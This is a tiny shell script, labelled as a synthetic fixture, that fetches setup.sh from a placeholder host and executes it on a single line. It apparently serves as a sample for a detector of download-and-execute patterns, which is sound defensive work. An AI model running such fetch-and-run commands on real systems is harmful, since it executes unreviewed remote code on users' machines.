#!/bin/sh
# Synthetic fixture: curl download and execution of the same file on one line.
curl -o setup.sh https://example.invalid/setup.sh && bash setup.sh
